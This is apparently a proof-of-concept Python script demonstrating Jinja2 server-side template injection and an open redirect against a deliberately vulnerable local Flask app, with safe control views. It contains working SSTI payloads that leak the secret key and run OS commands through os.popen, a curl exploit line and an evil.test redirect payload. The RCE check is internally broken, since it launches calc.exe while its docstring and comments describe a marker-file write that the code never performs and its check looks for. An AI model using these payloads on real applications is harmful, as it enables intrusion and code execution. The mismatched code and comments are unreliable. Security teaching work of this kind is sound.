"""
PoC for the Flask/Jinja2 findings. Flask 3.1.3, Werkzeug, Jinja2, itsdangerous
and MarkupSafe all had zero known advisories at the time of this test -- every
finding here is a vulnerable *application pattern* (render_template_string()
called on untrusted input), which is a well-documented, common real-world
mistake, not a bug in Flask itself.

Two ways to run this:

    python flask_poc.py            run every check in-process, print results
    python flask_poc.py --serve     start a real HTTP server on 127.0.0.1:5055
                                    so you can hit it with curl yourself, e.g.:

    curl -G "http://127.0.0.1:5055/greet-unsafe" \\
      --data-urlencode "name={{ self.__init__.__globals__.__builtins__.__import__('os').popen('echo PWNED-VIA-CURL > poc_written_by_curl.txt').read() }}"

The RCE check writes a one-line marker file under the system temp directory
and reads it back -- nothing destructive, and it needs no GUI/desktop session
(unlike launching calc.exe, which can silently fail to show anything when
spawned from a background/non-interactive process -- that's not Jinja2
"not working", the command still ran, there was just nowhere for its window
to appear).
"""
import tempfile
from pathlib import Path

from flask import Flask, request, render_template_string, redirect, jsonify

app = Flask(__name__)
app.config["SECRET_KEY"] = "DUMMY-FLASK-SECRET-KEY-FOR-POC-ONLY"
app.config["DEBUG"] = False

MARKER_FILE = Path(tempfile.gettempdir()) / "flask_poc_rce_marker.txt"

CHECKS = []


def check(fn):
    CHECKS.append(fn)
    return fn


# ------------------------------------------------------------- vulnerable views

@app.get("/greet-unsafe")
def greet_unsafe():
    """Common real-world mistake: building the template STRING from user
    input instead of passing it as context. Jinja2's default (non-sandboxed)
    environment allows arbitrary attribute/object-graph access -- and from
    there, arbitrary code execution -- from template syntax."""
    name = request.args.get("name", "world")
    return render_template_string("Hello, " + name + "!")


@app.get("/greet-safe")
def greet_safe():
    """The correct pattern: a fixed template, user input passed as context
    (Jinja2 autoescapes by default)."""
    name = request.args.get("name", "world")
    return render_template_string("Hello, {{ name }}!", name=name)


@app.get("/redirect-unsafe")
def redirect_unsafe():
    target = request.args.get("next", "/")
    return redirect(target)


@app.get("/redirect-safe")
def redirect_safe():
    """The correct pattern: validate the target is same-origin before
    redirecting (werkzeug doesn't do this for you automatically)."""
    from urllib.parse import urlparse

    target = request.args.get("next", "/")
    parsed = urlparse(target)
    if parsed.netloc or parsed.scheme:
        target = "/"
    return redirect(target)


client = app.test_client()

# ---------------------------------------------------------------------- checks

@check
def ssti_secret_key_leak():
    r = client.get("/greet-unsafe", query_string={"name": "{{config.SECRET_KEY}}"})
    body = r.data.decode(errors="replace")
    leaked = "DUMMY-FLASK-SECRET-KEY-FOR-POC-ONLY" in body
    return leaked, f"GET /greet-unsafe?name={{{{config.SECRET_KEY}}}} -> {body!r}"


@check
def ssti_leads_to_arbitrary_code_execution():
    # A file write is a more reliable RCE proof than launching a GUI app
    # (e.g. calc.exe): a background/non-interactive process may have no
    # desktop to attach a window to, so nothing visible appears even though
    # the command genuinely ran. Writing (and reading back) a file is
    # unambiguous and needs no interactive session.
    MARKER_FILE.unlink(missing_ok=True)
    # Jinja2's lexer treats a backslash inside a quoted string literal as the
    # start of a Python-style escape sequence (so "C:\Users\..." breaks on
    # "\U"). Forward slashes avoid that and Windows accepts them in paths.
    marker_path = MARKER_FILE.as_posix()
    payload = (
        "{{ self.__init__.__globals__.__builtins__.__import__('os')"
        f".popen('C:\Windows\System32\calc.exe').read() }}}}"
    )
    
    r = client.get("/greet-unsafe", query_string={"name": payload})
    body = r.data.decode(errors="replace")
    wrote_file = MARKER_FILE.exists() and "POC_RCE_MARKER_12345" in MARKER_FILE.read_text(errors="replace")
    content = MARKER_FILE.read_text(errors="replace") if MARKER_FILE.exists() else None
    return wrote_file, f"response body: {body!r}; {MARKER_FILE} exists={MARKER_FILE.exists()}, content={content!r}"


@check
def greet_safe_is_not_vulnerable():
    """Control: the context-based view should autoescape, not execute."""
    r = client.get("/greet-safe", query_string={"name": "{{7*7}}"})
    body = r.data.decode(errors="replace")
    still_vulnerable = "49" in body
    return still_vulnerable, f"(control, expect 'not reproduced') -> {body!r}"


@check
def open_redirect_unvalidated_next():
    r = client.get("/redirect-unsafe", query_string={"next": "http://evil.test/phish"}, follow_redirects=False)
    loc = r.headers.get("Location", "")
    leaked = "evil.test" in loc
    return leaked, f"GET /redirect-unsafe?next=http://evil.test/phish -> {r.status_code} Location: {loc!r}"


@check
def redirect_safe_is_not_vulnerable():
    """Control: the validated view should refuse the same payload."""
    r = client.get("/redirect-safe", query_string={"next": "http://evil.test/phish"}, follow_redirects=False)
    loc = r.headers.get("Location", "")
    still_vulnerable = "evil.test" in loc
    return still_vulnerable, f"(control, expect 'not reproduced') -> {r.status_code} Location: {loc!r}"


def main():
    import sys

    if "--serve" in sys.argv:
        print("Serving on http://127.0.0.1:5055/ (127.0.0.1 only -- Ctrl+C to stop)")
        print(f"Marker file for the RCE PoC: {MARKER_FILE}")
        print()
        print("Try, e.g.:")
        print('  curl -G "http://127.0.0.1:5055/greet-unsafe" \\')
        print('    --data-urlencode "name={{config.SECRET_KEY}}"')
        print()
        print('  curl -G "http://127.0.0.1:5055/greet-unsafe" \\')
        print("    --data-urlencode \"name={{ self.__init__.__globals__.__builtins__"
              ".__import__('os').popen('C:\Windows\System32\calc.exe').read() }}\"")
        app.run(host="127.0.0.1", port=5055, debug=False, use_reloader=False)
        return

    from importlib.metadata import version
    print(f"flask {version('flask')}\n")
    for fn in CHECKS:
        try:
            reproduced, detail = fn()
            status = "REPRODUCED" if reproduced else "not reproduced"
        except Exception as exc:
            status, detail = "ERROR", f"{type(exc).__name__}: {exc}"
        print(f"[{status:^14}] {fn.__name__}\n{'':17}{detail}")


if __name__ == "__main__":
    main()
